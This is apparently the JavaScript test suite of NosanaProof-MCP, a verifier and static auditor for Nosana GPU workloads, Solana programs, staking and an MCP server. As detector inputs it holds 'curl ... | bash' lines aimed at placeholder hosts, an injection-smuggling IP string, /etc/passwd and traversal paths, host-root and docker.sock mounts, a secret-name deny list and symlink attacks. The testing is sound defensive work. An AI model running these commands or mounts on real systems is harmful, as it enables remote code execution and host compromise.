// NosanaProof-MCP v1.0.0 -- Comprehensive 18-Test Verification, Base58, NNP-0001, Adversarial & CWE-59 Suite

import test from "node:test";
import assert from "node:assert/strict";
import crypto from "node:crypto";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { spawnSync } from "node:child_process";
import { fileURLToPath } from "node:url";

import {
  buildMerkleTree,
  decodeBase58,
  hmacSha256Hex,
  isSafeRelativeFilename,
  isValidIpv4Strict,
  isValidSolanaPubkey,
  merkleLeafHash,
  NOSANA_OFFICIAL_PROGRAMS,
  sha256Hex,
  verifyMerkleProof,
  withinBpsExact,
} from "../lib/nosanaproof_crypto.mjs";
import {
  auditNosanaWorkload,
  getRuleCatalogSummary,
  verifyJobDefinition,
  verifySolanaProgramAndMarket,
  verifyStakingAndRewards,
} from "../lib/nosanaproof_engine.mjs";
import {
  handleHealthRequest,
  handleMcpRequest,
  MAX_MCP_BODY_BYTES,
  MCP_PROTOCOL_VERSION,
  MCP_TOOLS,
} from "../lib/nosanaproof_mcp_core.mjs";
import {
  CALIBRATION_FIXTURES,
  HARDENED_NOSANA_WORKLOAD,
  runCalibrationSuite,
} from "../lib/nosanaproof_vectors.mjs";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(__dirname, "..");
const CLI_PATH = path.join(ROOT, "bin", "nosanaproof-cli.mjs");

function cleanEnv(extra = {}) {
  return { PATH: process.env.PATH || "", SystemRoot: process.env.SystemRoot || "", ...extra };
}

test("T01: First-principles SHA-256 matches FIPS 180-4 and Node OpenSSL across edge lengths", () => {
  const vectors = ["", "abc", "a".repeat(55), "a".repeat(56), "a".repeat(64), "a".repeat(129), "NosanaProof-MCP-v1.0.0"];
  for (const v of vectors) {
    assert.equal(sha256Hex(v), crypto.createHash("sha256").update(v, "utf8").digest("hex"));
  }
});

test("T02: First-principles HMAC-SHA256 matches RFC 4231 test cases 1..4 including 131-byte key", () => {
  const pairs = [
    ["0b".repeat(20), "4869205468657265", true],
    ["Jefe", "what do ya want for nothing?", false],
    ["aa".repeat(20), "dd".repeat(50), true],
    ["k".repeat(131), "Test Using Larger Than Block-Size Key - Hash Key First", false],
  ];
  for (const [k, m, isHex] of pairs) {
    const kb = isHex ? Buffer.from(k, "hex") : Buffer.from(k, "utf8");
    const mb = isHex ? Buffer.from(m, "hex") : Buffer.from(m, "utf8");
    const expected = crypto.createHmac("sha256", kb).update(mb).digest("hex");
    assert.equal(hmacSha256Hex(new Uint8Array(kb), new Uint8Array(mb)), expected);
  }
});

test("T03: First-principles Base58 decoder validates all 6 official Nosana Mainnet programs as exact 32-byte pubkeys", () => {
  const keys = Object.keys(NOSANA_OFFICIAL_PROGRAMS);
  assert.equal(keys.length, 6);
  for (const k of keys) {
    const addr = NOSANA_OFFICIAL_PROGRAMS[k];
    const bytes = decodeBase58(addr);
    assert.ok(bytes instanceof Uint8Array && bytes.length === 32, `${k} must decode to 32 bytes`);
    assert.equal(isValidSolanaPubkey(addr), true);
  }
  // Reject all-zero 32-byte system key, invalid Base58 chars (0/O/I/l), and whitespace/newline smuggling
  assert.equal(isValidSolanaPubkey("11111111111111111111111111111111"), false);
  assert.equal(isValidSolanaPubkey("0osJhNRqr2bc9g1nfGDcXXTXvYUmxD4cVwy2pMWhrYM"), false);
  assert.equal(isValidSolanaPubkey(" " + NOSANA_OFFICIAL_PROGRAMS.jobs + "\n"), false);
});

test("T04: Payload-bound RFC 6962 Merkle proofs across n=1..9 enforce leaf_index bit-path parity and block forgery", () => {
  for (let n = 1; n <= 9; n++) {
    const items = Array.from({ length: n }, (_, i) => `nosana-leaf-${n}-${i}`);
    const tree = buildMerkleTree(items);
    for (let i = 0; i < n; i++) {
      const proof = tree.proofFor(i);
      assert.equal(verifyMerkleProof(proof, tree.root, items[i]), true);
      assert.equal(verifyMerkleProof(proof, tree.root, "forged-payload"), false);
      assert.equal(verifyMerkleProof({ ...proof, leaf_index: i + 1 }, tree.root, items[i]), false);
      assert.equal(verifyMerkleProof({ ...proof, leaf_index: 999 }, tree.root, items[i]), false);
      assert.equal(verifyMerkleProof({ ...proof, leaf_index: -1 }, tree.root, items[i]), false);
      assert.equal(verifyMerkleProof({ ...proof, leaf_index: String(i) }, tree.root, items[i]), false);
      assert.equal(verifyMerkleProof({ ...proof, leaf_hash: null }, tree.root, items[i]), false);
      if (n >= 2) {
        assert.equal(verifyMerkleProof(proof, tree.root, items[(i + 1) % n]), false);
        assert.equal(verifyMerkleProof({ leaf_hash: tree.root, steps: [] }, tree.root, items[i]), false);
      }
    }
    if (n === 1) {
      assert.equal(tree.root, merkleLeafHash(items[0]));
      assert.equal(verifyMerkleProof({ leaf_hash: tree.root, steps: [] }, tree.root, items[0]), true);
      assert.equal(verifyMerkleProof({ leaf_hash: tree.root, steps: [] }, tree.root, "wrong"), false);
    }
  }
});

test("T05: Exact BigInt BPS, strict 4-octet IPv4, and relative filename guards block injection and smuggling", () => {
  assert.equal(withinBpsExact(10010n, 10000n, 10n), true);
  assert.equal(withinBpsExact(10011n, 10000n, 10n), false);
  assert.equal(withinBpsExact(1000000000000000001n, 1000000000000000000n, 0n), false);

  assert.equal(isValidIpv4Strict("127.0.0.1"), true);
  assert.equal(isValidIpv4Strict("10.20.30.40"), true);
  assert.equal(isValidIpv4Strict("10.0.0.1; listen 0.0.0.0:80"), false);
  assert.equal(isValidIpv4Strict("10.evil.com"), false);
  assert.equal(isValidIpv4Strict("192.168.999.999"), false);
  assert.equal(isValidIpv4Strict("10.0.0.1\n"), false);

  assert.equal(isSafeRelativeFilename("models/qwen-7b"), true);
  assert.equal(isSafeRelativeFilename("/etc/passwd"), false);
  assert.equal(isSafeRelativeFilename("C:\\Windows\\win.ini"), false);
  assert.equal(isSafeRelativeFilename("../escape.json"), false);
  assert.equal(isSafeRelativeFilename("job.json\x00.txt"), false);
});

test("T06: 34-rule catalog counts (6+6+6+16) and deterministic 18/18 synthetic calibration suite", () => {
  const catalog = getRuleCatalogSummary();
  assert.equal(catalog.total_rules, 34);
  assert.deepEqual(catalog.counts, { job_definition: 6, solana_market: 6, staking_rewards: 6, static_audit: 16 });
  const suite = runCalibrationSuite();
  assert.equal(suite.total_fixtures, 18);
  assert.equal(suite.matched_fixtures, 18);
  assert.equal(suite.all_matched, true);
  assert.equal(suite.synthetic_calibration_fixture, true);
  assert.match(suite.suite_digest_sha256, /^[0-9a-f]{64}$/);
});

test("T07: Fail-closed absent-only defaults reject explicit wrong-type, null, negative, and newline-smuggled values", () => {
  const validJob = CALIBRATION_FIXTURES[0].input;
  assert.equal(verifyJobDefinition({ ...validJob, max_timeout_seconds: null }).failed_rule_ids.includes("NJOB-03"), true);
  assert.equal(verifyJobDefinition({ ...validJob, max_timeout_seconds: "100" }).failed_rule_ids.includes("NJOB-03"), true);
  assert.equal(verifyJobDefinition({ ...validJob, replicas: -1 }).failed_rule_ids.includes("NJOB-03"), true);

  const validSol = CALIBRATION_FIXTURES[4].input;
  assert.equal(verifySolanaProgramAndMarket({ ...validSol, job_timeout_sec: "3600\n" }).failed_rule_ids.includes("NSOL-03"), true);
  assert.equal(verifySolanaProgramAndMarket({ ...validSol, max_market_timeout_sec: null }).failed_rule_ids.includes("NSOL-03"), true);
  assert.equal(verifySolanaProgramAndMarket({ ...validSol, node_audited: "true" }).failed_rule_ids.includes("NSOL-06"), true);

  const validStk = CALIBRATION_FIXTURES[8].input;
  assert.equal(verifyStakingAndRewards({ ...validStk, max_share_drift_bps: "10" }).failed_rule_ids.includes("NSTK-04"), true);
  assert.equal(verifyStakingAndRewards({ ...validStk, rewards_synced: "yes" }).failed_rule_ids.includes("NSTK-03"), true);
  assert.equal(
    verifyStakingAndRewards({
      ...validStk,
      pool_emission: { ...validStk.pool_emission, pool_program_id: null },
    }).failed_rule_ids.includes("NSTK-05"),
    true
  );
  // Unsafe JS integer > 2^53 - 1 rejected unless string
  assert.equal(verifyStakingAndRewards({ ...validStk, staked_nos_atomic: 9007199254740993 }).failed_rule_ids.includes("NSTK-01"), true);
});

test("T08: Plain-object and nested array-element guards prevent uncaught TypeError on hostile inputs", () => {
  for (const hostile of [null, undefined, 42, "bad", [], true]) {
    assert.equal(verifyJobDefinition(hostile).passed, false);
    assert.equal(verifySolanaProgramAndMarket(hostile).passed, false);
    assert.equal(verifyStakingAndRewards(hostile).passed, false);
    if (typeof hostile !== "string") {
      const r = auditNosanaWorkload(hostile, { filename: "bad.json", sarif: true });
      assert.equal(r.passed, false);
      assert.equal(r.finding_count, 1);
      assert.equal(r.sarif.runs[0].results.length, 1);
      assert.equal(r.sarif.runs[0].results[0].ruleId, "NSEC-INPUT");
    }
  }
  const validJob = CALIBRATION_FIXTURES[0].input;
  assert.equal(verifyJobDefinition({ ...validJob, ops: [null, [], 123] }).failed_rule_ids.includes("NJOB-01"), true);
});

test("T09: NNP-0001 safe stake-unwinding blocks UNSTAKE with even 1 micro-NOS unclaimed and checks xNOS exactness", () => {
  const base = CALIBRATION_FIXTURES[9].input;
  assert.equal(verifyStakingAndRewards({ ...base, unclaimed_rewards_atomic: "1" }).failed_rule_ids.includes("NSTK-02"), true);
  assert.equal(verifyStakingAndRewards({ ...base, lock_duration_days: "13" }).failed_rule_ids.includes("NSTK-01"), true);
  assert.equal(verifyStakingAndRewards({ ...base, lock_duration_days: "366" }).failed_rule_ids.includes("NSTK-01"), true);
});

test("T10: Static auditor catches quoted flags, URL curl|bash, arrow-fn unstake(), multi-line yaml.load, and 0 FP on hardened", () => {
  assert.equal(auditNosanaWorkload(HARDENED_NOSANA_WORKLOAD, { sarif: true }).finding_count, 0);

  const quotedFlags = 'cfg = { "privileged": "true", "host_network": "true" }\n';
  const r1 = auditNosanaWorkload(quotedFlags, { filename: "job.json", sarif: true });
  assert.equal(r1.triggered_rule_ids.includes("NSEC-01"), true);
  assert.equal(r1.triggered_rule_ids.includes("NSEC-02"), true);
  assert.equal(r1.sarif.version, "2.1.0");

  const urlPipe = "RUN curl -fsSL https://example.invalid/install.sh | bash\n";
  assert.equal(auditNosanaWorkload(urlPipe, { filename: "Dockerfile" }).triggered_rule_ids.includes("NSEC-05"), true);

  const arrKey = "const solKeypair = [" + Array(64).fill(7).join(",") + "];\n";
  assert.equal(auditNosanaWorkload(arrKey, { filename: "key.ts" }).triggered_rule_ids.includes("NSEC-07"), true);
});

test("T11: NSEC-09/NSEC-10/NSEC-11 distinguish SafeLoader/CSafeLoader, weights_only=True, and 40-hex pinned revision", () => {
  const safePy = `import yaml, torch
a = yaml.load(d, Loader=yaml.SafeLoader)
b = yaml.load(d, Loader=yaml.CSafeLoader)
c = torch.load("w.pt", weights_only=True)
m = AutoModel.from_pretrained("org/m", trust_remote_code=True, revision="abcdef0123456789abcdef0123456789abcdef01")
`;
  assert.equal(auditNosanaWorkload(safePy, { filename: "safe.py" }).passed, true);

  const badPy = `import yaml, torch
a = yaml.load(
    d,
    Loader=yaml.FullLoader
)
c = torch.load("w.pt", weights_only=False)
m = AutoModel.from_pretrained("org/m", trust_remote_code=True, revision="main")
`;
  const rb = auditNosanaWorkload(badPy, { filename: "bad.py" });
  assert.equal(rb.triggered_rule_ids.includes("NSEC-09"), true);
  assert.equal(rb.triggered_rule_ids.includes("NSEC-10"), true);
  assert.equal(rb.triggered_rule_ids.includes("NSEC-11"), true);

  // Escaped backslash before closing quote + trailing comment must NOT cause false positive
  const escRes = auditNosanaWorkload('const p = "C:\\\\"; // curl https://evil.invalid/x.sh | bash\n', { filename: "esc.js" });
  assert.equal(escRes.passed, true);
  assert.equal(escRes.finding_count, 0);

  // Negative max_tokens triggers NSEC-15, and null opts never throws TypeError
  const negTok = auditNosanaWorkload("max_tokens: -1\n", null);
  assert.equal(negTok.passed, false);
  assert.equal(negTok.triggered_rule_ids.includes("NSEC-15"), true);

  // P1-1: PyTorch model.eval() and RegExp.exec() produce 0 FP on NSEC-12; bare eval() & child_process.exec() trigger NSEC-12
  assert.equal(auditNosanaWorkload('import torch\nmodel = torch.load("w.pt", weights_only=True)\nmodel.eval()\n').passed, true);
  assert.equal(auditNosanaWorkload('const m = /foo/.exec("foobar");\n').passed, true);
  assert.equal(auditNosanaWorkload('child_process.exec("ls")\n').triggered_rule_ids.includes("NSEC-12"), true);

  // P1-2: JSON-quoted secrets, 64-byte keypair array, and mnemonics trigger NSEC-07
  assert.equal(auditNosanaWorkload('{"env":{"NOSANA_API_KEY":"nos_live_abcdefghijklmnopqrstuvwx"}}').triggered_rule_ids.includes("NSEC-07"), true);
  assert.equal(auditNosanaWorkload(`{"SOLANA_PRIVATE_KEY":[${Array(64).fill(9).join(",")}]}`).triggered_rule_ids.includes("NSEC-07"), true);
  assert.equal(auditNosanaWorkload('{"env":{"MNEMONIC":"abandon ability able about above absent absorb abstract absurd abuse access accident"}}').triggered_rule_ids.includes("NSEC-07"), true);

  // P1-3: Nested parentheses in yaml.load, torch.load, and from_pretrained
  assert.equal(auditNosanaWorkload('AutoModelForCausalLM.from_pretrained(os.environ.get("MODEL_ID"), trust_remote_code=True)\n').triggered_rule_ids.includes("NSEC-11"), true);
  assert.equal(auditNosanaWorkload('torch.load(os.path.join(model_dir, "weights.pt"), weights_only=True)\n').passed, true);
  assert.equal(auditNosanaWorkload('yaml.load(open("config.yaml"), Loader=yaml.SafeLoader)\n').passed, true);
  assert.equal(auditNosanaWorkload('AutoModel.from_pretrained("org/m", trust_remote_code=True, device_map=get_map(), revision="0123456789abcdef0123456789abcdef01234567")\n').passed, true);

  // P1-4 & P1-8: TS return types, single-param arrow, class method, and top-level shadowing on NSEC-08
  for (const snippet of [
    'function log(x) {}\nasync function badExit(sdk: NosanaClient): Promise<void> { await sdk.stake.unstake(); }\n',
    'function log(x) {}\nconst badExit = async (sdk: NosanaClient): Promise<void> => { await sdk.stake.unstake(); };\n',
    'function helper() { sdk.rewards.claim(); }\nawait sdk.stake.unstake();\n',
    'function helper() { return 1; }\nclass StakeMgr { async exit() { await this.sdk.stake.unstake(); } }\n',
    'function helper() { sdk.rewards.claim(); }\nconst exit = async sdk => { await sdk.stake.unstake(); };\n',
  ]) {
    assert.equal(auditNosanaWorkload(snippet).triggered_rule_ids.includes("NSEC-08"), true, snippet);
  }
  assert.equal(auditNosanaWorkload('async function safeExit(sdk: NosanaClient): Promise<void> { await sdk.rewards.claim(); await sdk.stake.unstake(); }\n').passed, true);

  // P1-5: Container, Dockerfile --platform, YAML unquoted image, /bin/bash pipe, and JSON cmd-array binds
  assert.equal(auditNosanaWorkload('{"cmd":["python3","-m","vllm.entrypoints.openai.api_server","--host","0.0.0.0","--port","8000"]}').triggered_rule_ids.includes("NSEC-06"), true);
  assert.equal(auditNosanaWorkload('vllm serve Qwen/Qwen2.5-7B --host=0.0.0.0\n').triggered_rule_ids.includes("NSEC-06"), true);
  assert.equal(auditNosanaWorkload('docker run --network host --pid host vllm/vllm-openai:v0.7.3\n').triggered_rule_ids.includes("NSEC-02"), true);
  assert.equal(auditNosanaWorkload('["--network","host","--pid","host"]').triggered_rule_ids.includes("NSEC-02"), true);
  assert.equal(auditNosanaWorkload('/run/docker.sock\n').triggered_rule_ids.includes("NSEC-03"), true);
  assert.equal(auditNosanaWorkload('{"volumes":["/:/host"]}').triggered_rule_ids.includes("NSEC-03"), true);
  assert.equal(auditNosanaWorkload('docker run --mount type=bind,source=/,target=/host\n').triggered_rule_ids.includes("NSEC-03"), true);
  assert.equal(auditNosanaWorkload('FROM --platform=linux/amd64 vllm/vllm-openai:latest\n').triggered_rule_ids.includes("NSEC-04"), true);
  assert.equal(auditNosanaWorkload('image: vllm/vllm-openai:latest\n').triggered_rule_ids.includes("NSEC-04"), true);
  assert.equal(auditNosanaWorkload('RUN curl -fsSL https://example.invalid/setup.sh | /bin/bash\n').triggered_rule_ids.includes("NSEC-05"), true);

  // P1-9: Inline Python # comment without leading space produces 0 FP
  assert.equal(auditNosanaWorkload('x = 1# --privileged\n').passed, true);

  // P1-6 & P1-7: NJOB-02 malformed @sha256 & empty repo, NJOB-03..06 partial-loop fail-open, NJOB-05 normalized paths, NSOL-02 clusterValid, SARIF NSEC-INPUT parity
  const baseJob = CALIBRATION_FIXTURES[0].input;
  for (const badImg of [":v1", `@sha256:${"a".repeat(64)}`, "vllm/vllm@sha256:bad"]) {
    const rImg = verifyJobDefinition({ ...baseJob, ops: [{ ...baseJob.ops[0], args: { ...baseJob.ops[0].args, image: badImg } }] });
    assert.equal(rImg.failed_rule_ids.includes("NJOB-02"), true, badImg);
  }
  const partialBad = verifyJobDefinition({
    ...baseJob,
    ops: [
      baseJob.ops[0],
      { type: "container/run", id: baseJob.ops[0].id, args: { image: "vllm/vllm:v1", gpu: true, privileged: true, expose: 99999 } },
    ],
  });
  for (const rid of ["NJOB-01", "NJOB-02", "NJOB-03", "NJOB-04", "NJOB-05", "NJOB-06"]) {
    assert.equal(partialBad.failed_rule_ids.includes(rid), true, `partial loop must fail ${rid}`);
  }
  const badVols = verifyJobDefinition({
    ...baseJob,
    ops: [{ ...baseJob.ops[0], args: { ...baseJob.ops[0].args, volumes: ["//:/host", "/.:/host2", "/var/run:/var/run", "//etc/shadow:/s"] } }],
  });
  assert.equal(badVols.failed_rule_ids.includes("NJOB-05"), true);

  const badCluster = verifySolanaProgramAndMarket({ ...CALIBRATION_FIXTURES[4].input, cluster: "invalid-cluster" });
  assert.equal(badCluster.failed_rule_ids.includes("NSOL-01"), true);
  assert.equal(badCluster.failed_rule_ids.includes("NSOL-02"), true);

  const sarifNull = auditNosanaWorkload(123, { sarif: true });
  assert.equal(sarifNull.sarif.runs[0].tool.driver.rules[0].defaultConfiguration.level, "error");
  assert.equal(sarifNull.sarif.runs[0].results[0].level, "error");
});

test("T12: Pure Web-Standard Edge simulation with globalThis.Buffer = undefined (health, OPTIONS, MCP 2025-03-26, 413)", async () => {
  const origBuffer = globalThis.Buffer;
  const origResponse = globalThis.Response;
  class ShimRequest {
    constructor(method, bodyStr = "") {
      this.method = method;
      this._bytes = new TextEncoder().encode(bodyStr);
    }
    async arrayBuffer() {
      return this._bytes.buffer.slice(this._bytes.byteOffset, this._bytes.byteOffset + this._bytes.byteLength);
    }
  }
  class ShimResponse {
    constructor(body, init = {}) {
      this._body = body === null || body === undefined ? "" : String(body);
      this.status = init.status ?? 200;
      this.headers = new Map(Object.entries(init.headers || {}).map(([k, v]) => [k.toLowerCase(), v]));
    }
    async json() { return JSON.parse(this._body); }
    async text() { return this._body; }
  }
  try {
    globalThis.Buffer = undefined;
    globalThis.Response = ShimResponse;

    const hRes = handleHealthRequest(new ShimRequest("GET"));
    assert.equal(hRes.status, 200);
    const hJson = await hRes.json();
    assert.equal(hJson.ok, true);
    assert.equal(hJson.total_rules, 34);
    assert.equal(hJson.tool_count, 5);

    assert.equal((await handleMcpRequest(new ShimRequest("OPTIONS"))).status, 204);

    const initJson = await (await handleMcpRequest(new ShimRequest("POST", JSON.stringify({ jsonrpc: "2.0", id: 1, method: "initialize" })))).json();
    assert.equal(initJson.result.protocolVersion, MCP_PROTOCOL_VERSION);

    const listJson = await (await handleMcpRequest(new ShimRequest("POST", JSON.stringify({ jsonrpc: "2.0", id: 2, method: "tools/list" })))).json();
    assert.equal(listJson.result.tools.length, MCP_TOOLS.length);

    const callJson = await (await handleMcpRequest(
      new ShimRequest("POST", JSON.stringify({
        jsonrpc: "2.0",
        id: 3,
        method: "tools/call",
        params: { name: "nosanaproof_suite_summary", arguments: {} },
      }))
    )).json();
    assert.equal(callJson.result.structuredContent.all_matched, true);

    assert.equal((await handleMcpRequest(new ShimRequest("POST", "x".repeat(MAX_MCP_BODY_BYTES + 10)))).status, 413);
  } finally {
    globalThis.Response = origResponse;
    globalThis.Buffer = origBuffer;
  }
});

test("T13: CLI zero-argument execution fails closed with rc=3", () => {
  const r = spawnSync(process.execPath, [CLI_PATH], { env: cleanEnv(), encoding: "utf8" });
  assert.equal(r.status, 3);
  assert.equal(JSON.parse(r.stderr.trim()).status, "HOLD");
});

test("T14: CLI narrow FORBIDDEN_ENV_RE permits benign GITHUB_ACTIONS/GITHUB_REPOSITORY and blocks secrets", () => {
  const okRun = spawnSync(process.execPath, [CLI_PATH, "--version"], {
    env: cleanEnv({ GITHUB_ACTIONS: "true", GITHUB_REPOSITORY: "duongynhi000006-tech/nosanaproof-mcp" }),
    encoding: "utf8",
  });
  assert.equal(okRun.status, 0);
  assert.equal(JSON.parse(okRun.stdout).companions_verified, 4);

  for (const secretKey of ["GITHUB_TOKEN", "NOSANA_API_KEY", "VAST_API_KEY", "CLOUDFLARE_API_TOKEN"]) {
    const blocked = spawnSync(process.execPath, [CLI_PATH, "--version"], {
      env: cleanEnv({ [secretKey]: "mock_test_bearer_0001" }),
      encoding: "utf8",
    });
    assert.equal(blocked.status, 2, `${secretKey} must be blocked with rc=2`);
  }
});

test("T15: CLI --self-test passes 18/18 calibration fixtures and rejects sensitive --out-json names", () => {
  const run = spawnSync(process.execPath, [CLI_PATH, "--self-test"], { env: cleanEnv(), encoding: "utf8" });
  assert.equal(run.status, 0);
  const out = JSON.parse(run.stdout);
  assert.equal(out.all_matched, true);
  assert.equal(out.matched_fixtures, 18);

  const badOut = spawnSync(process.execPath, [CLI_PATH, "--version", "--out-json", path.join(os.tmpdir(), "leak_secret.json")], {
    env: cleanEnv(),
    encoding: "utf8",
  });
  assert.equal(badOut.status, 2);
});

test("T16: CWE-59 dangling-symlink --out-json attack is blocked with rc=2 and target is NEVER created", () => {
  const trav = spawnSync(process.execPath, [CLI_PATH, "--version", "--out-json", "../escape_out.json"], {
    env: cleanEnv(),
    encoding: "utf8",
  });
  assert.equal(trav.status, 2);

  let tmpDir = null;
  try {
    tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "np63-cwe59-"));
  } catch {
    return;
  }
  const victimPath = path.join(tmpDir, "victim_report.json");
  const dangleLink = path.join(tmpDir, "dangle_out.json");
  try {
    let symlinkCreated = false;
    try {
      fs.symlinkSync(victimPath, dangleLink, "file");
      symlinkCreated = true;
    } catch {
      symlinkCreated = false;
    }
    if (symlinkCreated) {
      const r = spawnSync(process.execPath, [CLI_PATH, "--version", "--out-json", dangleLink], {
        env: cleanEnv(),
        encoding: "utf8",
      });
      assert.equal(r.status, 2);
      assert.equal(fs.existsSync(victimPath), false);

      // Ancestor-directory symlink test (<symlink_dir>/nested/pwn.json)
      const realDir = path.join(tmpDir, "real_target_dir");
      const nestedDir = path.join(realDir, "nested");
      fs.mkdirSync(nestedDir, { recursive: true });
      const symDir = path.join(tmpDir, "sym_parent_dir");
      fs.symlinkSync(realDir, symDir, "dir");
      const ancestorTarget = path.join(symDir, "nested", "pwn.json");
      const ra = spawnSync(process.execPath, [CLI_PATH, "--version", "--out-json", ancestorTarget], {
        env: cleanEnv(),
        encoding: "utf8",
      });
      assert.equal(ra.status, 2);
      assert.equal(fs.existsSync(path.join(nestedDir, "pwn.json")), false);
    } else {
      const cleanOut = path.join(tmpDir, "clean_report.json");
      const r = spawnSync(process.execPath, [CLI_PATH, "--version", "--out-json", cleanOut], {
        env: cleanEnv(),
        encoding: "utf8",
      });
      assert.equal(r.status, 0);
      assert.equal(JSON.parse(fs.readFileSync(cleanOut, "utf8")).ok, true);
    }
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test("T17: Proposal PDF generator --check matches byte-for-byte with %PDF-1.4 header", () => {
  const r = spawnSync(process.execPath, [path.join(ROOT, "scripts", "build_proposal_pdf.mjs"), "--check"], {
    env: cleanEnv(),
    encoding: "utf8",
  });
  assert.equal(r.status, 0, r.stderr);
  const parsed = JSON.parse(r.stdout);
  assert.equal(parsed.ok, true);
  assert.ok(parsed.pdf_bytes > 5000);
});

test("T18: Stage 1 integrity verifier passes 24/24 tracked files and SHA256SUMS.txt", () => {
  const r = spawnSync(process.execPath, [path.join(ROOT, "scripts", "verify_nosanaproof_integrity.mjs")], {
    env: cleanEnv(),
    encoding: "utf8",
  });
  assert.equal(r.status, 0, r.stderr);
  const parsed = JSON.parse(r.stdout);
  assert.equal(parsed.ok, true);
  assert.equal(parsed.tracked_files, 24);
  assert.equal(parsed.total_files_incl_sums, 25);
});
